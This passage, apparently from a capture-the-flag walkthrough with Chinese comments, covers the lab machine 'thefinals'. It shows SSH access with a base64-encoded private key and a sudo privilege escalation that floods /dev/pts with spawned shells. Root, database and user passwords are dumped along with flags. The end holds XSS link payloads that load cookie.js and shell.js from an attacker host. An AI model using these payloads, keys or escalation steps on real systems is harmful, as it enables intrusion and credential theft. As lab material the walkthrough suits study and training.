[0:56:26] dingtom@192.168.31.187:~ $ echo 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNBMXduMDk0cGhPcXNmYm8rbzNDQllpTjN4QTE2eW1LU2JYMlVZMzJ4L0FFd0FBQUpnRGMvWVVBM1AyCkZBQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQTF3bjA5NHBoT3FzZmJvK28zQ0JZaU4zeEExNnltS1NiWDJVWTMyeC9BRXcKQUFBRUN2N2tmZW9YT1FDaTVDUklXZEhpRFQ1dXBLeVkzdlF4QWxLbXhFUXpSWkxEWENmVDNpbUU2cXg5dWo2amNJRmlJMwpmRURYcktZcEp0ZlpSamZiSDhBVEFBQUFFbkp2YjNSQWRHaGxabWx1WVd4ekxtaHRkZ0VDQXc9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K' | base64 -d > id_rsa

[0:56:26] dingtom@192.168.31.187:~ $ echo 'LS0tLS1CRUdJTiBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0KYjNCbGJuTnphQzFyWlhrdGRqRUFBQUFBQkc1dmJtVUFBQUFFYm05dVpRQUFBQUFBQUFBQkFBQUFNd0FBQUF0emMyZ3RaVwpReU5UVXhPUUFBQUNBMXduMDk0cGhPcXNmYm8rbzNDQllpTjN4QTE2eW1LU2JYMlVZMzJ4L0FFd0FBQUpnRGMvWVVBM1AyCkZBQUFBQXR6YzJndFpXUXlOVFV4T1FBQUFDQTF3bjA5NHBoT3FzZmJvK28zQ0JZaU4zeEExNnltS1NiWDJVWTMyeC9BRXcKQUFBRUN2N2tmZW9YT1FDaTVDUklXZEhpRFQ1dXBLeVkzdlF4QWxLbXhFUXpSWkxEWENmVDNpbUU2cXg5dWo2amNJRmlJMwpmRURYcktZcEp0ZlpSamZiSDhBVEFBQUFFbkp2YjNSQWRHaGxabWx1WVd4ekxtaHRkZ0VDQXc9PQotLS0tLUVORCBPUEVOU1NIIFBSSVZBVEUgS0VZLS0tLS0K' | base64 -d > id_rsa

[0:56:33] dingtom@192.168.31.187:~ $ chmod 600 id_rsa

[0:58:01] dingtom@192.168.31.187:~ $ ssh scotty@thefinals.hmv -i id_rsa

thefinals:~$ id
uid=1002(scotty) gid=100(users) groups=100(users),100(users)

thefinals:~/cns_boardcast$ sudo -l
Matching Defaults entries for scotty on thefinals:
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

Runas and Command-specific defaults for scotty:
    Defaults!/usr/sbin/visudo env_keep+="SUDO_EDITOR EDITOR VISUAL"

User scotty may run the following commands on thefinals:
    (ALL) NOPASSWD: /sbin/secret

thefinals:~/cns_boardcast$ file /sbin/secret
/sbin/secret: executable, regular file, no read permission

thefinals:~/cns_boardcast$ /sbin/secret
/bin/sh: can't open '/sbin/secret': Permission denied
```

这种一般就是 shell 脚本

```text
thefinals:~/cns_boardcast$ sudo /sbin/secret
/sbin/secret: line 2: can't create /dev/pts/99: Permission denied

thefinals:~/cns_boardcast$ ls -la /dev/pts
total 0
drwxr-xr-x    2 root     root             0 May  2 11:47 .
drwxr-xr-x   14 root     root          2840 May  2 11:47 ..
crw--w----    1 apache   tty       136,   0 May  2 12:57 0
crw--w----    1 scotty   tty       136,   1 May  2 13:02 1
c---------    1 root     root        5,   2 May  2 11:47 ptmx

thefinals:~$ cat pts.sh
for i in $(seq 0 97)
do
    python -c 'import pty; pty.spawn("/bin/ash")' &
done

thefinals:~$ sudo /sbin/secret
thefinals:~$ root:p8RuoQGTtlKLAjuF1Tpy5wX

thefinals:~$ mysql -uroot -p
mysql: Deprecated program name. It will be removed in a future release, use '/usr/bin/mariadb' instead
Enter password:
Welcome to the MariaDB monitor.  Commands end with ; or \g.
Your MariaDB connection id is 15
Server version: 11.4.5-MariaDB Alpine Linux

Copyright (c) 2000, 2018, Oracle, MariaDB Corporation Ab and others.

Type 'help;' or '\h' for help. Type '\c' to clear the current input statement.

MariaDB [(none)]> show databases;
+--------------------+
| Database           |
+--------------------+
| information_schema |
| mysql              |
| performance_schema |
| secret             |
| sys                |
| test               |
| typecho_db         |
+--------------------+
7 rows in set (0.013 sec)

MariaDB [(none)]> use secret;
Reading table information for completion of table and column names
You can turn off this feature to get a quicker startup with -A

Database changed

MariaDB [secret]> show tables;
+------------------+
| Tables_in_secret |
+------------------+
| user             |
+------------------+
1 row in set (0.000 sec)

MariaDB [secret]> select * from user;
+----+----------+-------------------------+
| id | username | password                |
+----+----------+-------------------------+
|  1 | root     | BvIpFDyB4kNbkyqJGwMzLcK |
+----+----------+-------------------------+

~ # cat root.flag
 _____      __   __      ______
/\  __\    /\ "-.\ \    /\  ___\
\ \ \___   \ \ \-.  \   \ \___  \
 \ \____\   \ \_\\"\_\   \ \_____\
  \/____/    \/_/ \/_/    \/_____/

flag{8c5daa407626d218e962041dd8fd8f37913e56e32a6f06725da403175be0b9ff}

~ # cat note.txt
ssh://root@thefinals.hmv:BvIpFDyB4kNbkyqJGwMzLcK
ssh://staff@thefinals.hmv:qDCsBTj30cQyityMh3Rnyys
ssh://june@thefinals.hmv:aYTmcORsUrmwaKa7C2DBLCh
ssh://scotty@thefinals.hmv:uuUoqAETern4v5tW2iMFs47

mariadb://root@localhost:p8RuoQGTtlKLAjuF1Tpy5wX

mariadb://typecho_u@typecho_db@localhost:QLTkbviW71CSRZtGWIQdB6s

typecho://staff@thefinals.hmv:n3nPbqEOhs6eTcchyqXTXWi
typecho://june@thefinals.hmv:DihPQiQqNO75vv8zNBzLwUm

flag{4b5d61daf3e2e5ba57019f617012ad0919c2a6c29e11912aeadef2820be8f298}
canyoureachthefinals -> sha256

flag{8c5daa407626d218e962041dd8fd8f37913e56e32a6f06725da403175be0b9ff}
youfinallyreachedthefinals -> sha256

THE FINALS is a great FPS game. A lot of inspiration comes from games. Try it on http://reachthefinals.com/
```

原页链接（显示文字与地址不同）

```text
http://xxxxxx/%22%3e%3c/a%3e%3cscript%3ealert(1)%3c/script%3e%3ca/href=%22#
http://192.168.31.187:8000/cookie.js%22%3e%3c/a%3e%3cscript/src=http:/192.168.31.187:8000/cookie.js%3e%3c/script%3e%3ca/href=%22#
http://192.168.31.187:8000/shell.js%22%3e%3c/a%3e%3cscript/src=http:/192.168.31.187:8000/shell.js%3e%3c/script%3e%3ca/href=%22#
```
